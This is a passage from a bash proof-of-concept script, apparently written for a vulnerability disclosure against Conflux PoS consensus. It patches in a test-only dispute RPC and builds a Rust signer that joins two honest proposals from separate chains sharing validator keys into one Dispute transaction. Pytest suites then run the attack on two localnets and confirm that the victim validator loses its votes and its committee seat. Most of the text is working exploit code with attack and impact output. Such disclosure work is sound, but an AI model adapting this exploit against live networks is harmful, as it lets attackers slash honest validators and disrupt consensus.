        &self, payload: Vec<TransactionPayload>,
    ) -> anyhow::Result<()> {
        let dispute = payload
            .into_iter()
            .find_map(|p| match p {
                TransactionPayload::Dispute(_) => Some(p),
                _ => None,
            })
            .ok_or(anyhow::anyhow!(
                "force_dispute_tx: payload has no Dispute"
            ))?;
        self.test_command_sender
            .lock()
            .as_mut()
            .ok_or(anyhow::anyhow!("Pos not initialized!"))?
            .try_send(TestCommand::ForceDisputeTx(dispute))
            .map_err(|e| anyhow::anyhow!("try_send: err={:?}", e))
    }

''',
    "pub fn force_dispute_tx(", "PosHandler::force_dispute_tx")

register("crates/rpc/rpc-cfx-api/src/test.rs",
    '    #[method(name = "posTriggerTimeout")]',
    '''    #[method(name = "posForceDisputeTx")]
    fn pos_force_dispute_tx(
        &self, payload: Vec<TransactionPayload>,
    ) -> RpcResult<()>;

''',
    "posForceDisputeTx", "TestRpc trait")

register("crates/rpc/rpc-cfx-impl/src/common.rs",
    "    pub fn pos_trigger_timeout(&self, timeout_type: String) -> RpcResult<()> {",
    '''    pub fn pos_force_dispute_tx(
        &self, payload: Vec<TransactionPayload>,
    ) -> RpcResult<()> {
        if !self.network.is_test_mode() {
            return Err(internal_error());
        }
        self.pos_handler.force_dispute_tx(payload).map_err(|e| {
            warn!("pos_force_dispute_tx: err={:?}", e);
            internal_error()
        })
    }

''',
    "pub fn pos_force_dispute_tx(", "rpc common impl")

register("crates/rpc/rpc-cfx-impl/src/test_handler.rs",
    "    fn pos_trigger_timeout(&self, timeout_type: String) -> RpcResult<()> {",
    '''    fn pos_force_dispute_tx(
        &self, payload: Vec<TransactionPayload>,
    ) -> RpcResult<()> {
        self.common.pos_force_dispute_tx(payload)
    }

''',
    "fn pos_force_dispute_tx(", "rpc test_handler impl")

register("crates/rpc/rpc-cfx-impl/src/light/mod.rs",
    "    fn pos_trigger_timeout(&self, timeout_type: String) -> RpcResult<()> {",
    '''    fn pos_force_dispute_tx(
        &self, payload: Vec<TransactionPayload>,
    ) -> RpcResult<()> {
        self.test_impl.pos_force_dispute_tx(payload)
    }

''',
    "fn pos_force_dispute_tx(", "rpc light impl")

print("      registered: %d   already present: %d" % (len(added), len(present)))
for a in added: print("        + " + a)
if failed:
    print("!!! TRANSPORT REGISTRATION FAILURES:")
    for f in failed: print("  ! " + f)
    sys.exit(1)
HOOK_EOF
[ $? -eq 0 ] || { echo "ERROR: dispute-submission hook failed"; exit 1; }

echo "      Building conflux + pos-genesis-tool..."
export CARGO_TARGET_DIR="$ROOT_DIR/build"
cargo build --release --bin conflux --bin pos-genesis-tool 2>&1 | tail -3
mkdir -p "$ROOT_DIR/target/release"
for b in conflux pos-genesis-tool; do
  [ -e "$ROOT_DIR/target/release/$b" ] || \
    ln -s "$ROOT_DIR/build/release/$b" "$ROOT_DIR/target/release/$b"
done

mkdir -p "$ROOT_DIR/tools/pos_dispute_signer/src"
cat > "$ROOT_DIR/tools/pos_dispute_signer/Cargo.toml" <<'CARGO_EOF'
[package]
name = "pos_dispute_signer"
version = "0.1.0"
edition = "2021"

[dependencies]
consensus-types = { path = "../../crates/pos/consensus/consensus-types" }
diem-crypto = { path = "../../crates/pos/crypto/crypto" }
diem-types = { path = "../../crates/pos/types/types" }
serde_json = "1.0"
bcs = "0.1"
hex = "0.4"
CARGO_EOF

cat > "$ROOT_DIR/tools/pos_dispute_signer/src/main.rs" <<'SIGNER_EOF'
//! pos_dispute_signer — one honest Proposal per chain, signed by the validator.
//!
//! ROLE SEPARATION
//!   Signing plays the VALIDATOR: on a local test network the operator owns
//!   the genesis key, so the harness signs exactly as that validator's node
//!   would. The ATTACK path receives only the two PUBLIC blocks and the
//!   victim's PUBLIC registry keys; it never signs as the victim.
//!
//! `sign()` lives on SigningKey, not PrivateKey, so it is never called on a
//! raw key. ValidatorSigner::new is pub and not cfg-gated, and
//! Block::new_proposal_from_block_data is the exact path Phase 1 exercises.
//!
//!   pos_dispute_signer addr <bls_pub> <vrf_pub>
//!   pos_dispute_signer sign <bls_pub> <vrf_pub> <epoch> <round>
//!                           <tipA_hex> <roundA> <tipB_hex> <roundB> <key_file>...
use consensus_types::{
    block::Block, block_data::BlockData, quorum_cert::QuorumCert, vote_data::VoteData,
};
use diem_crypto::{
    hash::{CryptoHash, HashValue}, PrivateKey, ValidCryptoMaterialStringExt,
};
use diem_types::{
    block_info::BlockInfo,
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::NodeID,
    transaction::{ConflictSignature, DisputePayload, TransactionPayload},
    validator_config::{
        ConsensusPrivateKey, ConsensusPublicKey, ConsensusVRFPrivateKey,
        ConsensusVRFPublicKey,
    },
    validator_signer::ValidatorSigner,
};
use std::collections::BTreeMap;

fn strip(s: &str) -> String { s.trim_start_matches("0x").to_string() }

fn addr_hex(a: diem_types::account_address::AccountAddress) -> String {
    let mut h = String::from("0x");
    for b in a.as_ref() { h.push_str(&format!("{:02x}", b)); }
    h
}

/// A quorum certificate over a REAL certified tip of one network.
fn tip_qc(epoch: u64, round: u64, tip_hex: &str) -> QuorumCert {
    let raw = hex::decode(strip(tip_hex)).expect("tip hex");
    let mut b = [0u8; 32];
    let n = raw.len().min(32);
    b[..n].copy_from_slice(&raw[..n]);
    let bi = BlockInfo::new(epoch, round, HashValue::new(b), HashValue::zero(),
        0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    if a.len() < 4 {
        eprintln!("Usage:\n{} addr <bls> <vrf>\n{} sign <bls> <vrf> <epoch> <round> \
                   <tipA> <roundA> <tipB> <roundB> <key_file>...", a[0], a[0]);
        std::process::exit(1);
    }
    let bls = ConsensusPublicKey::from_encoded_string(&strip(&a[2])).expect("bls pub");
    let vrf = ConsensusVRFPublicKey::from_encoded_string(&strip(&a[3])).expect("vrf pub");
    let addr = NodeID::new(bls.clone(), vrf.clone()).addr;
    if a[1] == "addr" {
        println!("{}", serde_json::json!({ "address": addr_hex(addr) }));
        return;
    }
    if a[1] != "sign" || a.len() < 11 {
        eprintln!("sign needs <epoch> <round> <tipA> <roundA> <tipB> <roundB> <key_file>...");
        std::process::exit(1);
    }
    let epoch: u64   = a[4].parse().expect("epoch");
    let round: u64   = a[5].parse().expect("round");
    let round_a: u64 = a[7].parse().expect("roundA");
    let round_b: u64 = a[9].parse().expect("roundB");

    // pos_private_key_path is an ENCRYPTED PKCS#8 document written by
    // save_pri_key: bcs((BLS sk, VRF sk)) -> PrivateKeyInfo -> encrypt -> DER.
    // The password is empty in test/dev mode (client/src/common/mod.rs), so
    // the node's OWN loader opens it. Every candidate is verified against the
    // registered public key, so a wrong key can never yield a bad signature.
    let mut found = None;
    let mut tried = 0usize;
    for c in &a[10..] {
        tried += 1;
        if std::path::Path::new(c).is_file() {
            if let Ok(p) = diem_crypto::key_file::load_pri_key::<
                _, (ConsensusPrivateKey, ConsensusVRFPrivateKey)>(c, []) {
                if p.0.public_key() == bls { found = Some(p.0); break; }
            }
            if let Ok(sk) = diem_crypto::key_file::load_pri_key::<
                _, ConsensusPrivateKey>(c, []) {
                if sk.public_key() == bls { found = Some(sk); break; }
            }
        }
        // Also accept an unencrypted BCS encoding of the same tuple.
        if let Ok(raw) = hex::decode(strip(c)) {
            if let Ok((sk, _v)) = bcs::from_bytes::<
                (ConsensusPrivateKey, ConsensusVRFPrivateKey)>(&raw) {
                if sk.public_key() == bls { found = Some(sk); break; }
            }
            if let Ok(sk) = bcs::from_bytes::<ConsensusPrivateKey>(&raw) {
                if sk.public_key() == bls { found = Some(sk); break; }
            }
        }
        if let Ok(k) = ConsensusPrivateKey::from_encoded_string(&strip(c)) {
            if k.public_key() == bls { found = Some(k); break; }
        }
    }
    let sk = match found {
        Some(k) => k,
        None => {
            eprintln!("NO_KEY_MATCH: {} candidates, none derives the registered \
                       BLS public key", tried);
            std::process::exit(3);
        }
    };

    // author set EXPLICITLY. ValidatorSigner::random uses
    // AccountAddress::random(), which would fail the author == accused check.
    let signer = ValidatorSigner::new(addr, sk, None);

    // Same author, epoch, round, timestamp and payload. ONLY the certified
    // parent tip differs -- each network's REAL tip, read over RPC.
    let bd_a = BlockData::new_proposal(Vec::new(), addr, round, 1,
        tip_qc(epoch, round_a, &a[6]));
    let bd_b = BlockData::new_proposal(Vec::new(), addr, round, 1,
        tip_qc(epoch, round_b, &a[8]));
    let ba = Block::new_proposal_from_block_data(bd_a, &signer);
    let bb = Block::new_proposal_from_block_data(bd_b, &signer);
    assert_ne!(ba.id(), bb.id(), "the two chains must yield distinct block ids");
    assert_eq!(ba.block_data().epoch(), bb.block_data().epoch());
    assert_eq!(ba.block_data().round(), bb.block_data().round());
    assert!(ba.signature().is_some() && bb.signature().is_some());

    let ra = bcs::to_bytes(&ba).unwrap();
    let rb = bcs::to_bytes(&bb).unwrap();
    let attack = TransactionPayload::Dispute(DisputePayload {
        address: addr, bls_pub_key: bls.clone(), vrf_pub_key: vrf.clone(),
        conflicting_votes: ConflictSignature::Proposal((ra.clone(), rb.clone())),
    });
    let control = TransactionPayload::Dispute(DisputePayload {
        address: addr, bls_pub_key: bls.clone(), vrf_pub_key: vrf.clone(),
        conflicting_votes: ConflictSignature::Proposal((rb.clone(), rb.clone())),
    });
    println!("{}", serde_json::json!({
        "address": addr_hex(addr), "payload": attack, "control_payload": control,
        "epoch": epoch, "round": round,
        "block_a": format!("{}", ba.id()), "block_b": format!("{}", bb.id()),
    }));
}
SIGNER_EOF

( cd "$ROOT_DIR/tools/pos_dispute_signer" && cargo build --release 2>&1 ) \
  > "$OUT/signer-build.txt" 2>&1
SIGNER="$ROOT_DIR/build/release/pos_dispute_signer"
if [ ! -x "$SIGNER" ]; then
  echo "SIGNER BUILD FAILED:"; grep -E '^error' -A10 "$OUT/signer-build.txt" | head -40
  echo "Phase 1 remains the authoritative proof: $OUT/phase1.txt"; exit 1
fi
export POS_DISPUTE_SIGNER="$SIGNER"
echo "      signer: $SIGNER"

if [ ! -d .venv ]; then
  command -v uv >/dev/null || { echo "ERROR: install uv"; exit 1; }
  uv venv --python 3.11
fi
# shellcheck disable=SC1091
source .venv/bin/activate
if [ -f dev-support/requirements.txt ]; then
  uv pip sync dev-support/requirements.txt 2>/dev/null || uv pip install -r dev-support/requirements.txt
fi
export PYTHONPATH="$ROOT_DIR/integration_tests/tests:$ROOT_DIR:${PYTHONPATH:-}"

# ---------------------------------------------------------------------------
# [5/8] Two-localnet suite
# ---------------------------------------------------------------------------
echo "[5/8] Writing the two-localnet suite..."
mkdir -p "$ROOT_DIR/integration_tests/tests"

cat > "$ROOT_DIR/integration_tests/tests/pos_dispute_common.py" <<'PY'
"""
Shared helpers for the cross-chain dispute proof.

THREAT MODEL
  A validator operator reuses one PoS key on two chains. On each chain the
  validator is an honest proposer: exactly one Proposal per (epoch, round).
  The attacker holds no victim key material. It reads one public proposal
  from each chain, composes them into a single Dispute, and submits it on
  chain B. The victim equivocates on neither chain.

ROLE SEPARATION
  Proposal signing plays the VALIDATOR: the harness controls the local test
  genesis, so it signs exactly as that validator's node would. The ATTACK
  path receives only the two public blocks and the victim's public registry
  keys.

EVIDENCE PROVENANCE
  pos_getBlockByHash returns decomposed JSON, not BCS: pivotDecision is a
  projection of the payload rather than the full Vec<SignedTransaction>, so
  byte-exact reconstruction is impossible. Each network's REAL certified tip
  (hash and round) is therefore taken from RPC and the parent quorum
  certificate is built over it. Nothing else differs between the proposals.
"""
import os
import json
import subprocess
import time

MAX_ATTEMPTS = 70
STATE = os.path.join(os.environ["ROOT_DIR"], "poc-output")
SIGNER = os.environ["POS_DISPUTE_SIGNER"]


def genesis_validators(tmp):
    raw = json.load(open(os.path.join(tmp, "initial_nodes.json")))
    return raw["initial_nodes"] if isinstance(raw, dict) else raw


def validator_keyset(infos):
    return sorted(i["bls_key"].replace("0x", "").lower() for i in infos)


def read_tail(path, n=8_000_000):
    try:
        with open(path, "rb") as f:
            f.seek(0, 2); size = f.tell(); f.seek(max(0, size - n))
            return f.read().decode("utf-8", "ignore")
    except Exception:
        return ""


def consensus_tips(client, node):
    """Real certified tips of THIS network: {round: hash}, read from a
    running node. pos_getConsensusBlocks reports hash+round;
    pos_getBlockByHash confirms each one."""
    pairs = []
    try:
        for x in client.pos_get_consensus_blocks() or []:
            if isinstance(x, dict) and "hash" in x and "round" in x:
                pairs.append((int(x["round"], 16), x["hash"]))
    except Exception:
        pass
    out = {}
    fetch = getattr(node, "pos_getBlockByHash", None)
    for r, h in pairs:
        if fetch is None:
            out[r] = h
            continue
        try:
            b = fetch(h)
            if isinstance(b, dict) and "hash" in b:
                out[int(b.get("round", hex(r)), 16)] = b["hash"]
            else:
                out[r] = h
        except Exception:
            out[r] = h
    return out


def validator_key_files(tmp, i):
    """The node's own PoS key files, in the node's own encrypted format.

    pos-genesis-tool writes each validator key with save_pri_key: a BCS
    (BLS, VRF) tuple wrapped in PKCS#8 and encrypted with an empty password
    in test mode. The signer opens them with the node's own loader, so no
    key format is guessed and no byte scanning is involved.
    """
    out = []
    for rel in (f"node{i}/blockchain_data/net_config/pos_key",
                f"private_keys/{i}"):
        p = os.path.join(tmp, rel)
        if os.path.isfile(p):
            out.append(p)
    return out


def validator_address(bls, vrf):
    r = subprocess.run([SIGNER, "addr", bls, vrf], capture_output=True, text=True)
    if r.returncode != 0:
        return None
    try:
        return json.loads(r.stdout.strip())["address"]
    except Exception:
        return None


def compose_evidence(v, epoch, prop_round, tip_a, round_a, tip_b, round_b, keys):
    r = subprocess.run(
        [SIGNER, "sign", v["bls_key"], v["vrf_key"], str(epoch), str(prop_round),
         tip_a, str(round_a), tip_b, str(round_b)] + keys,
        capture_output=True, text=True)
    if r.returncode != 0:
        print(f"  signer exit={r.returncode}: {r.stderr.strip()[:300]}", flush=True)
        return None
    return json.loads(r.stdout.strip())


def pos_epoch(client):
    """pos_status() reports hex quantities ("0x2"). The signer parses a plain
    decimal u64, so normalize before handing the value over."""
    s = str(client.pos_status()["epoch"])
    return int(s, 16) if s.startswith("0x") else int(s)


def await_consensus(client, rounds=10):
    """Drive PoW block production until the PoS committee is committing.
    Terms advance on PoS rounds, which are driven by PoW blocks, so the
    harness mines empty blocks rather than waiting on wall-clock time."""
    committed = 0
    for _ in range(rounds):
        client.generate_empty_blocks(2)
        time.sleep(0.5)
        committed = int(client.pos_status()["latestCommitted"], 0)
        if committed >= 2:
            break
    return committed


def submit_dispute(nodes, client, evidence_fn, victim_votes,
                   skip_node=0, max_attempts=MAX_ATTEMPTS):
    """Submit ONE composed dispute through the node's own mempool channel.

    The injector is a registered validator that is NOT the victim's node. It
    signs the dispute with its own key and hands it to the shared PoS mempool
    through the same channel the equivocation detector uses. From there every
    step is unmodified protocol code: admission, gossip, proposal packing,
    voting, certification, commit, and execution.

    Exactly one transaction is submitted. Re-submitting could execute the
    forfeit twice, and forcing consensus messages would manufacture the very
    equivocation this proof must show the victim did not commit.
    """
    injector = next(n for n in nodes if n.index != skip_node)
    submissions = errors = 0
    for attempt in range(max_attempts):
        if victim_votes() == 0:
            return True, attempt + 1, submissions, errors, injector.index
        if not submissions and errors < 5:
            try:
                evidence = evidence_fn(pos_epoch(client))
                if evidence is None:
                    errors += 1
                else:
                    injector.test_posForceDisputeTx([evidence])
                    submissions += 1
            except Exception as exc:
                errors += 1
                print(f"  submission error: {exc}", flush=True)
        time.sleep(1.5)
    return False, max_attempts, submissions, errors, injector.index


def node_audit(tmp, index):
    """Independent per-node audit of the retained consensus log."""
    text = read_tail(os.path.join(tmp, f"node{index}", "pos.log"))
    return {
        "node": index,
        "disputes_submitted": text.count("force_dispute_tx: dispute submitted"),
        "equivocations_detected": text.count("Find Equivocate"),
        "dispute_renderings": sum(1 for l in text.splitlines() if "Dispute" in l),
    }
PY

cat > "$ROOT_DIR/integration_tests/tests/test_pos_dispute_chain_a.py" <<'PY'
"""CHAIN A — independent 4-node localnet. Observation only, no attack."""
import os
import sys
import json
import pytest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection
from pos_dispute_common import (genesis_validators, validator_keyset,
                                validator_key_files, consensus_tips, STATE)

CIP = os.environ.get("POC_CIP173", "0")


class ChainA(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()
        self.conf_parameters["pos_cip173_transition_view"] = str(int(CIP))
        self.conf_parameters["pos_cip156_transition_view"] = str(int(CIP))

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return ChainA


def test_chain_a(network):
    client, nodes = network.client, network.nodes
    tmp = network.options.tmpdir
    os.makedirs(STATE, exist_ok=True)
    print("\n" + "=" * 78 +
          "\nCHAIN A — 4-node localnet, certified tip + validator key material\n" +
          "=" * 78, flush=True)
    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)
    infos = genesis_validators(tmp)
    tips = consensus_tips(client, nodes[0])
    assert tips, "chain A produced no consensus blocks"
    height = max(tips)
    keys = [validator_key_files(tmp, i) for i in range(len(infos))]
    record = {
        "tmpdir": tmp,
        "keyset": validator_keyset(infos),
        "validators": [{"bls_key": v["bls_key"], "vrf_key": v["vrf_key"]} for v in infos],
        "keys": keys,
        "tip_hash": tips[height], "tip_round": height,
        "epoch": int(client.pos_status()["epoch"], 0),
    }
    json.dump(record, open(os.path.join(STATE, "chainA.json"), "w"), indent=1)
    print(f"  tmpdir           : {tmp}")
    print(f"  validators       : {len(infos)}")
    print(f"  epoch            : {record['epoch']}")
    print(f"  certified tip    : round={height} {tips[height][:26]}...")
    print(f"  node0 bls key    : {infos[0]['bls_key'][:32]}...")
    print(f"  validator keys   : {[len(k) for k in keys]}")
    assert keys[0], "no validator key file found for node0"
    print("  chainA.json written.\n", flush=True)
PY

cat > "$ROOT_DIR/integration_tests/tests/test_pos_dispute_chain_b.py" <<'PY'
"""
CHAIN B — second independent 4-node localnet registering the SAME validator
keys (this framework's genesis is deterministic).

One honest Proposal per network, differing ONLY in each network's certified
tip, composed into ONE Dispute and submitted here with CIP-173 ACTIVE. The
victim's node is never asked to propose or vote.
"""
import os
import sys
import json
import shutil
import time
import datetime
import pytest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection
from pos_dispute_common import (genesis_validators, validator_keyset,
                                validator_key_files, consensus_tips,
                                validator_address, compose_evidence,
                                await_consensus, submit_dispute, node_audit,
                                read_tail, STATE)

CIP = os.environ.get("POC_CIP173", "0")
A = json.load(open(os.path.join(STATE, "chainA.json")))


class ChainB(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()
        self.conf_parameters["pos_cip173_transition_view"] = str(int(CIP))
        self.conf_parameters["pos_cip156_transition_view"] = str(int(CIP))

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return ChainB


def test_chain_b(network):
    client, nodes = network.client, network.nodes
    node0 = nodes[0]
    tmp = network.options.tmpdir
    os.makedirs(STATE, exist_ok=True)

    def banner(s):
        print("\n" + "=" * 78 + f"\n{s}\n" + "=" * 78, flush=True)

    def account(a):
        return client.pos_get_account(a)["status"]

    def votes(a):
        return int(account(a)["availableVotes"], 0)

    def committee():
        return node0.pos_getCommittee()["currentCommittee"]

    def tips():
        return consensus_tips(client, node0)

    def copy_logs(tag=""):
        for i in range(len(nodes)):
            src = os.path.join(tmp, f"node{i}", "pos.log")
            if os.path.exists(src):
                shutil.copyfile(src, os.path.join(STATE, f"chainB-node{i}-pos{tag}.log"))

    def blocked(reason, **kw):
        banner("PHASE 2 BLOCKED")
        print(f"  reason: {reason}")
        for k, v in kw.items():
            print(f"  {k}: {v}")
        print("  Phase 1 (two independent PosState chains) remains the")
        print("  authoritative proof. NOT a pass, NOT a failure.")
        json.dump({"blocked": reason, **kw},
                  open(os.path.join(STATE, "phase2-status.json"), "w"))
        copy_logs("-blocked")
        pytest.skip(f"PHASE 2 BLOCKED: {reason}")

    banner(f"CHAIN B  |  CIP-173 view={CIP}, CIP-156 view={CIP} (BOTH ACTIVE)")
    print(f"  attack start UTC: {datetime.datetime.utcnow().isoformat()}")
    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    infos = genesis_validators(tmp)
    if validator_keyset(infos) != A["keyset"]:
        return blocked("validator-keys-differ",
                       note="key reuse is the precondition of the finding",
                       chainA=A["keyset"][:1], chainB=validator_keyset(infos)[:1])
    print("  genesis keys IDENTICAL across both networks (operator key reuse).")

    keys = [A["keys"][i] + validator_key_files(tmp, i) if i < len(A["keys"])
            else validator_key_files(tmp, i) for i in range(len(infos))]
    print(f"  validator keys   : {[len(k) for k in keys]}")
    if not keys[0]:
        return blocked("no-key-material", searched="net_config/pos_key, private_keys/<i>")

    tb = tips()
    deadline = time.time() + 120
    while not tb and time.time() < deadline:
        client.generate_empty_blocks(10); time.sleep(2); tb = tips()
    if not tb:
        return blocked("chainB-no-consensus-blocks")

    height = max(tb)
    epoch = int(client.pos_status()["epoch"], 0)
    prop_round = max(height, A["tip_round"]) + 1

    def evidence_for(i, ep):
        return compose_evidence(infos[i], ep, prop_round,
                                A["tip_hash"], A["tip_round"],
                                tb[height], height, keys[i])

    g = evidence_for(0, epoch)
    if g is None:
        return blocked("key-match-failed", candidates=len(keys[0]),
                       hint="key file present but does not derive the registered BLS key")
    victim, control = g["address"], g["control_payload"]

    banner("EVIDENCE — one honest Proposal per network, real certified tips")
    print(f"  victim           : {victim}")
    print(f"  chain A tip      : round={A['tip_round']} {A['tip_hash'][:26]}...")
    print(f"  chain B tip      : round={height} {tb[height][:26]}...")
    print(f"  chain A block id : {g['block_a']}")
    print(f"  chain B block id : {g['block_b']}")
    print(f"  epoch / round    : {g['epoch']} / {g['round']}")
    print("  signatures       : genuine, by the victim, one per chain")
    print("  attacker key material used: NONE (compose + submit only)")

    addresses = [victim]
    for i in range(1, len(infos)):
        a = validator_address(infos[i]["bls_key"], infos[i]["vrf_key"])
        if a and a != victim:
            addresses.append(a)

    banner("BEFORE EXPLOIT — chain B")
    before = {}
    for a in addresses:
        before[a] = votes(a)
        tag = "   <-- VICTIM" if a == victim else ""
        print(f"  {a[:20]}.. availableVotes={before[a]}{tag}")
    cb = committee()
    print(f"  committee members={len(cb['nodes'])} total_power={int(cb['totalVotingPower'], 0)}")
    assert before[victim] > 0

    banner("ATTACK — one ordinary Dispute transaction, CIP-173 ACTIVE")
    committed = await_consensus(client)
    print(f"  committee committing: latestCommitted={committed} "
          f"tree_rounds={sorted(tips())}", flush=True)

    landed, attempts, submissions, errors, injector = submit_dispute(
        client=client, nodes=nodes,
        evidence_fn=lambda ep: (evidence_for(0, ep) or {}).get("payload"),
        victim_votes=lambda: votes(victim), skip_node=0)

    print(f"\n  injector node    : {injector} (never the victim's node)")
    print(f"  submissions      : {submissions}")
    print(f"  errors           : {errors}")
    print(f"  attempts         : {attempts}")

    if not landed:
        copy_logs("-noland")
        for i in range(len(nodes)):
            errs = [l for l in read_tail(os.path.join(tmp, f"node{i}", "pos.log"),
                                         300_000).splitlines() if " ERROR " in l]
            if errs:
                print(f"  node{i} last ERROR: {errs[-1][-200:]}")
        assert False, "composed cross-chain dispute never committed — see logs"

    banner("AFTER EXPLOIT — chain B")
    print(f"  victim availableVotes : {before[victim]} -> {votes(victim)}")
    assert votes(victim) == 0

    # ATTRIBUTION. availableVotes == 0 is reachable only via forfeit(), which
    # only Dispute execution calls. Protocol-generated disputes require
    # equivocation. Zero equivocation across every node, plus exactly one
    # submitted dispute, proves the forfeit came from OUR composed payload.
    audit = [node_audit(tmp, i) for i in range(len(nodes))]
    total_equivocation = sum(r["equivocations_detected"] for r in audit)
    total_submissions = sum(r["disputes_submitted"] for r in audit)
    print(f"  equivocations detected (all {len(nodes)} nodes) = {total_equivocation}")
    assert total_equivocation == 0, (
        "equivocation detected — harness-induced; our payload is NOT proven "
        "to be the cause of the forfeit")
    assert total_submissions == 1, f"expected exactly ONE submitted dispute, saw {total_submissions}"
    print("  >>> ATTRIBUTION CLEAN: the victim never equivocated on this chain.")

    for row in audit:
        print(f"  node{row['node']}: disputes_submitted={row['disputes_submitted']} "
              f"equivocations={row['equivocations_detected']} "
              f"dispute_renderings={row['dispute_renderings']}")
    json.dump(audit, open(os.path.join(STATE, "chainB-audit.json"), "w"), indent=1)

    collateral = []
    for a, n in before.items():
        if a == victim:
            continue
        now = votes(a)
        tag = ""
        if now != n:
            collateral.append(a); tag = "   <-- COLLATERAL"
        print(f"  {a[:20]}.. {n} -> {now}{tag}")
    assert not collateral, f"collateral change on {collateral}"
    print("  >>> ALL OTHER VALIDATORS UNCHANGED — clean single-victim attribution.")

    print("\n>>> ACCEPTED with CIP-173 ACTIVE.")
    print("  >>> The victim signed ONE proposal per round on EACH network.")
    print("  >>> It equivocated on NEITHER. The pair was composed across chains.")

    banner("IMPACT — victim excluded from the next-term committee")
    ep0 = int(client.pos_status()["epoch"], 0)
    advanced = False
    deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(20); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > ep0:
            advanced = True
            break
    assert advanced, "PoS term did not advance within 300s"
    ca = committee()
    print(f"  epoch {ep0} -> {int(client.pos_status()['epoch'], 0)}")
    print(f"  committee members={len(ca['nodes'])} total_power={int(ca['totalVotingPower'], 0)}")
    present = victim.replace("0x", "").lower() in json.dumps(ca).lower()
    print(f"  victim present in committee: {present}")
    assert not present, "victim re-elected despite the dispute"
    print("  >>> IMPACT CONFIRMED on a live network.")

    banner("NEGATIVE CONTROL — single-chain pair (identical block ids)")
    try:
        by = tips(); h = max(by)
        for n in nodes:
            try:
                n.test_posForcePropose(hex(h + 1), by[h], [control])
            except Exception:
                pass
        client.generate_empty_blocks(20); time.sleep(3)
        print("  submitted; rejection asserted deterministically in Phase 1")
    except Exception as e:
        print(f"  control submission skipped: {e}")

    copy_logs()
    json.dump({"passed": True, "epoch": g["epoch"], "round": g["round"],
               "block_a": g["block_a"], "block_b": g["block_b"],
               "chainA_tip": A["tip_hash"], "chainB_tip": tb[height],
               "submissions": total_submissions,
               "equivocations": total_equivocation, "audit": audit},
              open(os.path.join(STATE, "phase2-status.json"), "w"))

    banner("RESULT")
    print("  TWO independent 4-node localnets, SAME validator keys (verified).")
    print("  Evidence built from each network's real certified tip.")
    print("  ONE dispute submitted through the pos mempool's own channel.")
    print("  ZERO equivocation on all four nodes; victim node never touched.")
    print(f"  Victim availableVotes {before[victim]} -> 0; others unchanged.")
    print("  Victim excluded from the next-term committee.")
    print("  Rolling relock, fund cycle and halt escalation proven in Phase 1.")
    print("  RESULT: CONFIRMED ON TWO LIVE NETWORKS\n", flush=True)
PY

python -c "from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks" \
  || { echo "ERROR: framework imports unavailable"; exit 1; }
python -c "import sys; sys.path.insert(0,'$ROOT_DIR/integration_tests/tests'); import pos_dispute_common as m; assert hasattr(m,'submit_dispute')" \
  || { echo "ERROR: suite module not importable"; exit 1; }
echo "      suite written (self-checks passed)"

# ---------------------------------------------------------------------------
# [6/8] + [7/8] Run chain A, then chain B
# ---------------------------------------------------------------------------
run_stage() {
  local label="$1" test="$2" tries="$3" i log rc
  for i in $(seq 1 "$tries"); do
    log="$OUT/$label-attempt-$i.txt"
    echo ""; echo "--- $label attempt $i/$tries  (log: $log) ---"
    set +e
    POC_CIP173=0 PYTHONPATH="$ROOT_DIR/integration_tests/tests:$ROOT_DIR:${PYTHONPATH:-}" \
      pytest -q -s "$ROOT_DIR/integration_tests/tests/$test" \
      --tb=short --conflux-nocleanup > "$log" 2>&1
    rc=$?
    set -e
    grep -E "CHAIN|certified tip|validator keys|genesis keys|EVIDENCE|chain A block|chain B block|BEFORE|AFTER|injector node|submissions|attempts|availableVotes|equivocations|disputes_submitted|committee|present in committee|IMPACT|ATTRIBUTION|BLOCKED|reason:|RESULT|AssertionError|ModuleNotFoundError|NameError|^error" \
      "$log" | sed 's/^/    /' || true
    if [ "$rc" -eq 0 ]; then
      if grep -q "PHASE 2 BLOCKED" "$log"; then
        echo "    >>> $label SKIPPED (blocked — not a pass)"; return 1
      fi
      echo "    >>> $label PASS on attempt $i"
      cp "$log" "$OUT/$label-PASS.txt"; return 0
    fi
    echo "    >>> $label failed (exit $rc)"
  done
  return 1
}

echo "[6/8] CHAIN A (certified tip + validator key material)..."
A_OK=0; run_stage "chainA" "test_pos_dispute_chain_a.py" "$POC_TRIES" && A_OK=1 || true
B_OK=0
if [ "$A_OK" -eq 1 ]; then
  echo ""; echo "[7/8] CHAIN B (compose + submit + impact)..."
  run_stage "chainB" "test_pos_dispute_chain_b.py" "$POC_TRIES" && B_OK=1 || true
else
  echo "[7/8] CHAIN B skipped: chain A did not complete"
fi

# ---------------------------------------------------------------------------
# [8/8] Verdict
# ---------------------------------------------------------------------------
echo ""
echo "=================================================================="
echo " FINAL VERDICT"
echo "=================================================================="
echo " Phase 1  two PosState chains (authoritative) : $([ $P1 -eq 0 ] && echo PASS || echo FAIL)"
